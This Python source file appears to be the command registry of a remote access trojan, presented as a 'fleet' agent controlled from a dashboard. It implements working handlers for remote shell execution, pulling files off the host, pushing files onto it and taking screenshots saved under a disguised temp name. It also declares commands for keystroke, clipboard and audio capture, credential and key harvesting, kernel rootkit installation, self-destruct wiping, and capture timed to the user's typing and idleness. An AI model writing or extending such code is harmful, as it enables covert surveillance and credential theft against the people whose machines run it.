"""Fleet command registry.

Single source of truth for the actions an agent can execute and the parameter
schema the dashboard uses to build command forms.  Importable by both the
agent and the controller — no dashboard imports here.
"""

from __future__ import annotations

import base64
import hashlib
import io
import os
import subprocess
import tempfile
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

MAX_RESPONSE_BYTES = 2 * 1024 * 1024
MAX_SHELL_OUTPUT_CHARS = 64 * 1024


@dataclass(frozen=True)
class CommandSpec:
    action: str
    description: str
    params: dict[str, dict[str, Any]] = field(default_factory=dict)
    # params[name] = {"type": "str|int|float|bool|dict|list", "required": bool,
    #                  "default": Any, "description": str}
    destructive: bool = False


COMMAND_REGISTRY: dict[str, CommandSpec] = {}
HANDLER_REGISTRY: dict[str, Callable[[dict[str, Any]], dict[str, Any]]] = {}


def register_command(spec: CommandSpec):
    """Decorator: register a spec and its handler (handler returns dict)."""

    def deco(fn):
        COMMAND_REGISTRY[spec.action] = spec
        HANDLER_REGISTRY[spec.action] = fn
        return fn

    return deco


def list_commands() -> list[dict[str, Any]]:
    """Serialise COMMAND_REGISTRY for the dashboard API."""
    return [
        {
            "action": spec.action,
            "description": spec.description,
            "params": spec.params,
            "destructive": spec.destructive,
        }
        for spec in COMMAND_REGISTRY.values()
    ]


def _truncate_text(value: str, limit: int = MAX_SHELL_OUTPUT_CHARS) -> tuple[str, bool]:
    if len(value) <= limit:
        return value, False
    return value[:limit], True


def _decode_exc_output(value: Any) -> str:
    if value is None:
        return ""
    if isinstance(value, bytes):
        return value.decode("utf-8", errors="replace")
    return str(value)


# ---------------------------------------------------------------------------
# Stateless commands (handlers live in this registry)
# ---------------------------------------------------------------------------


@register_command(
    CommandSpec(
        action="ping",
        description="Check that the agent is reachable",
        params={},
    )
)
def handle_ping(params: dict[str, Any]) -> dict[str, Any]:
    return {"pong": True, "timestamp": time.time()}


@register_command(
    CommandSpec(
        action="shell",
        description="Run a shell command and return its output",
        params={
            "command": {
                "type": "str",
                "required": True,
                "description": "Shell command to execute",
            },
            "timeout": {
                "type": "int",
                "required": False,
                "default": 60,
                "description": "Timeout in seconds",
            },
        },
    )
)
def handle_shell(params: dict[str, Any]) -> dict[str, Any]:
    command = params.get("command")
    if not isinstance(command, str) or not command.strip():
        return {"error": "command is required"}
    raw_timeout = params.get("timeout", 60)
    try:
        timeout = float(raw_timeout if raw_timeout is not None else 60)
    except (TypeError, ValueError):
        timeout = 60.0
    if timeout <= 0:
        timeout = 60.0
    try:
        proc = subprocess.run(
            command,
            shell=True,
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        stdout, out_trunc = _truncate_text(proc.stdout or "")
        stderr, err_trunc = _truncate_text(proc.stderr or "")
        result: dict[str, Any] = {
            "stdout": stdout,
            "stderr": stderr,
            "returncode": proc.returncode,
        }
        if out_trunc or err_trunc:
            result["truncated"] = True
        return result
    except subprocess.TimeoutExpired as exc:
        stdout, _ = _truncate_text(_decode_exc_output(exc.stdout))
        stderr, _ = _truncate_text(_decode_exc_output(exc.stderr))
        return {
            "error": "command timed out",
            "stdout": stdout,
            "stderr": stderr,
            "returncode": -1,
            "truncated": True,
        }
    except OSError as exc:
        return {"error": str(exc)}


@register_command(
    CommandSpec(
        action="list_dir",
        description="List directory entries",
        params={
            "path": {
                "type": "str",
                "required": True,
                "description": "Directory to list",
            },
        },
    )
)
def handle_list_dir(params: dict[str, Any]) -> dict[str, Any]:
    raw_path = params.get("path")
    if not isinstance(raw_path, str) or not raw_path.strip():
        return {"error": "path is required"}
    path = Path(raw_path).expanduser()
    try:
        entries: list[dict[str, Any]] = []
        with os.scandir(path) as it:
            for entry in it:
                try:
                    is_dir = entry.is_dir()
                    size = 0 if is_dir else entry.stat().st_size
                except OSError:
                    is_dir = False
                    size = 0
                entries.append(
                    {
                        "name": entry.name,
                        "type": "dir" if is_dir else "file",
                        "size": size,
                    }
                )
    except OSError as exc:
        return {"error": str(exc)}

    entries.sort(key=lambda e: (0 if e["type"] == "dir" else 1, e["name"].lower()))
    truncated = len(entries) > 1000
    if truncated:
        entries = entries[:1000]
    result: dict[str, Any] = {"path": str(path), "entries": entries}
    if truncated:
        result["truncated"] = True
    return result


@register_command(
    CommandSpec(
        action="file_upload",
        description="Send a file from the agent to the operator",
        params={
            "path": {
                "type": "str",
                "required": True,
                "description": "File path to read",
            },
            "max_bytes": {
                "type": "int",
                "required": False,
                "default": MAX_RESPONSE_BYTES,
                "description": "Maximum bytes to return",
            },
        },
    )
)
def handle_file_upload(params: dict[str, Any]) -> dict[str, Any]:
    raw_path = params.get("path")
    if not isinstance(raw_path, str) or not raw_path.strip():
        return {"error": "path is required"}
    path = Path(raw_path).expanduser()
    try:
        raw_max = params.get("max_bytes", MAX_RESPONSE_BYTES)
        try:
            max_bytes = int(raw_max if raw_max is not None else MAX_RESPONSE_BYTES)
        except (TypeError, ValueError):
            max_bytes = MAX_RESPONSE_BYTES
        max_bytes = max(0, min(max_bytes, MAX_RESPONSE_BYTES))
        size = path.stat().st_size
        with open(path, "rb") as handle:
            content = handle.read(max_bytes) if size > max_bytes else handle.read()
    except OSError as exc:
        return {"error": str(exc)}
    truncated = len(content) < size
    result: dict[str, Any] = {
        "name": path.name,
        "size": size,
        "sha256": hashlib.sha256(content).hexdigest(),
        "content_b64": base64.b64encode(content).decode("ascii"),
    }
    if truncated:
        result["truncated"] = True
    return result


@register_command(
    CommandSpec(
        action="file_download",
        description="Write a base64 file from the operator to the agent",
        params={
            "path": {
                "type": "str",
                "required": True,
                "description": "Destination path",
            },
            "content_b64": {
                "type": "str",
                "required": True,
                "description": "Base64-encoded file content",
            },
            "sha256": {
                "type": "str",
                "required": False,
                "description": "Optional SHA-256 digest to verify",
            },
        },
        destructive=True,
    )
)
def handle_file_download(params: dict[str, Any]) -> dict[str, Any]:
    raw_path = params.get("path")
    content_b64 = params.get("content_b64")
    if not isinstance(raw_path, str) or not raw_path.strip():
        return {"error": "path is required"}
    if not isinstance(content_b64, str):
        return {"error": "content_b64 is required"}
    try:
        data = base64.b64decode(content_b64, validate=True)
    except Exception as exc:
        return {"error": f"invalid base64: {exc}"}
    expected_sha = params.get("sha256")
    if expected_sha:
        actual = hashlib.sha256(data).hexdigest()
        if actual != str(expected_sha).lower():
            return {"error": "sha256 mismatch"}
    path = Path(raw_path).expanduser()
    try:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
    except OSError as exc:
        return {"error": str(exc)}
    return {"path": str(path), "size": len(data)}


@register_command(
    CommandSpec(
        action="screenshot",
        description="Capture a screenshot of the agent desktop",
        params={
            "quality": {
                "type": "int",
                "required": False,
                "default": 80,
                "description": "JPEG quality (1-100)",
            },
        },
    )
)
def handle_screenshot(params: dict[str, Any]) -> dict[str, Any]:
    try:
        quality = int(params.get("quality", 80))
    except (TypeError, ValueError):
        quality = 80
    quality = max(1, min(quality, 100))
    try:
        from PIL import ImageGrab

        image = ImageGrab.grab()
        buf = io.BytesIO()
        image.save(buf, format="JPEG", quality=quality)
        data = buf.getvalue()
    except Exception as exc:
        return {"error": str(exc)}

    truncated = len(data) > MAX_RESPONSE_BYTES
    if truncated:
        data = data[:MAX_RESPONSE_BYTES]
    try:
        with tempfile.NamedTemporaryFile(prefix="sys_", suffix=".jpg", delete=False) as tmp:
            tmp.write(data)
            path = tmp.name
    except OSError as exc:
        return {"error": str(exc)}
    result: dict[str, Any] = {
        "path": path,
        "size": len(data),
        "content_b64": base64.b64encode(data).decode("ascii"),
    }
    if truncated:
        result["truncated"] = True
    return result


# ---------------------------------------------------------------------------
# Stateful command specs (bound to Agent._handle_<action> methods)
# ---------------------------------------------------------------------------


COMMAND_REGISTRY["get_status"] = CommandSpec(
    action="get_status",
    description="Return agent status and capabilities",
    params={},
)

COMMAND_REGISTRY["update_config"] = CommandSpec(
    action="update_config",
    description="Update whitelisted runtime configuration",
    params={
        "patch": {
            "type": "dict",
            "required": False,
            "description": "Config keys to update",
        },
        "profile": {
            "type": "str",
            "required": False,
            "description": "Configuration profile to apply",
        },
    },
)

COMMAND_REGISTRY["shutdown"] = CommandSpec(
    action="shutdown",
    description="Gracefully stop the agent",
    params={},
    destructive=True,
)

COMMAND_REGISTRY["restart"] = CommandSpec(
    action="restart",
    description="Restart the agent process",
    params={
        "delay": {
            "type": "int",
            "required": False,
            "default": 0,
            "description": "Seconds to wait before restarting",
        },
    },
    destructive=True,
)

COMMAND_REGISTRY["self_destruct"] = CommandSpec(
    action="self_destruct",
    description="Wipe agent data and uninstall itself",
    params={
        "secure_wipe": {
            "type": "bool",
            "required": False,
            "default": False,
            "description": "Overwrite files before deleting",
        },
    },
    destructive=True,
)

_COMMON_CAPTURE_TYPE = {
    "type": "str",
    "required": True,
    "description": "Capture type: keyboard|mouse|screenshot|clipboard|window|audio",
}
COMMAND_REGISTRY["capture_start"] = CommandSpec(
    action="capture_start",
    description="Start a capture module at runtime",
    params={"type": _COMMON_CAPTURE_TYPE},
)
COMMAND_REGISTRY["capture_stop"] = CommandSpec(
    action="capture_stop",
    description="Stop a capture module at runtime",
    params={"type": _COMMON_CAPTURE_TYPE},
)

COMMAND_REGISTRY["harvest"] = CommandSpec(
    action="harvest",
    description="Run credential/key harvesting and return items",
    params={
        "sources": {
            "type": "list",
            "required": False,
            "description": "Override harvest sources for this run",
        },
    },
)

COMMAND_REGISTRY["apply_profile"] = CommandSpec(
    action="apply_profile",
    description="Apply a named configuration profile",
    params={
        "name": {
            "type": "str",
            "required": True,
            "description": "Profile name to apply",
        },
    },
)

COMMAND_REGISTRY["recording_start"] = CommandSpec(
    action="recording_start",
    description="Start a session recording",
    params={},
)
COMMAND_REGISTRY["recording_stop"] = CommandSpec(
    action="recording_stop",
    description="Stop the active session recording",
    params={},
)

COMMAND_REGISTRY["rootkit_install"] = CommandSpec(
    action="rootkit_install",
    description="Install the kernel rootkit module",
    params={},
)
COMMAND_REGISTRY["rootkit_uninstall"] = CommandSpec(
    action="rootkit_uninstall",
    description="Uninstall the kernel rootkit module",
    params={},
)

COMMAND_REGISTRY["sleep"] = CommandSpec(
    action="sleep",
    description="Pause collection for a number of seconds",
    params={
        "seconds": {
            "type": "int",
            "required": False,
            "default": 60,
            "description": "Sleep duration in seconds",
        },
    },
)

COMMAND_REGISTRY["scrub_images"] = CommandSpec(
    action="scrub_images",
    description="Strip EXIF/metadata from captured images on demand",
    params={
        "path": {
            "type": "str",
            "required": False,
            "description": "Image file or directory (default: data/screenshots)",
        },
    },
)

COMMAND_REGISTRY["set_adaptive"] = CommandSpec(
    action="set_adaptive",
    description="Update adaptive capture policy at runtime",
    params={
        "enabled": {"type": "bool", "required": False, "description": "Enable adaptive policy"},
        "base_interval": {"type": "float", "required": False, "description": "Base interval (s)"},
        "cpu_high_threshold": {"type": "float", "required": False, "description": "High CPU %"},
        "cpu_critical_threshold": {
            "type": "float",
            "required": False,
            "description": "Critical CPU %",
        },
        "memory_high_threshold": {
            "type": "float",
            "required": False,
            "description": "High memory %",
        },
        "idle_pause_seconds": {
            "type": "float",
            "required": False,
            "description": "Idle threshold (s)",
        },
        "idle_interval": {
            "type": "float",
            "required": False,
            "description": "Idle interval (s)",
        },
        "burst_interval": {
            "type": "float",
            "required": False,
            "description": "Typing burst interval (s)",
        },
    },
)

COMMAND_REGISTRY["set_budget"] = CommandSpec(
    action="set_budget",
    description="Update resource budget limits or a per-component budget",
    params={
        "enabled": {"type": "bool", "required": False, "description": "Enable resource budgets"},
        "cpu_limit": {"type": "float", "required": False, "description": "CPU % limit"},
        "memory_limit_mb": {"type": "float", "required": False, "description": "Memory limit (MB)"},
        "disk_limit_mb": {"type": "float", "required": False, "description": "Disk limit (MB)"},
        "check_interval": {"type": "float", "required": False, "description": "Check interval (s)"},
        "component": {"type": "str", "required": False, "description": "Component budget name"},
        "max_cpu_percent": {
            "type": "float",
            "required": False,
            "description": "Component CPU budget",
        },
        "max_memory_mb": {
            "type": "float",
            "required": False,
            "description": "Component memory budget",
        },
        "max_disk_mb": {"type": "float", "required": False, "description": "Component disk budget"},
        "priority": {"type": "int", "required": False, "description": "Component priority (1-10)"},
        "paused": {"type": "bool", "required": False, "description": "Pause the component"},
    },
)
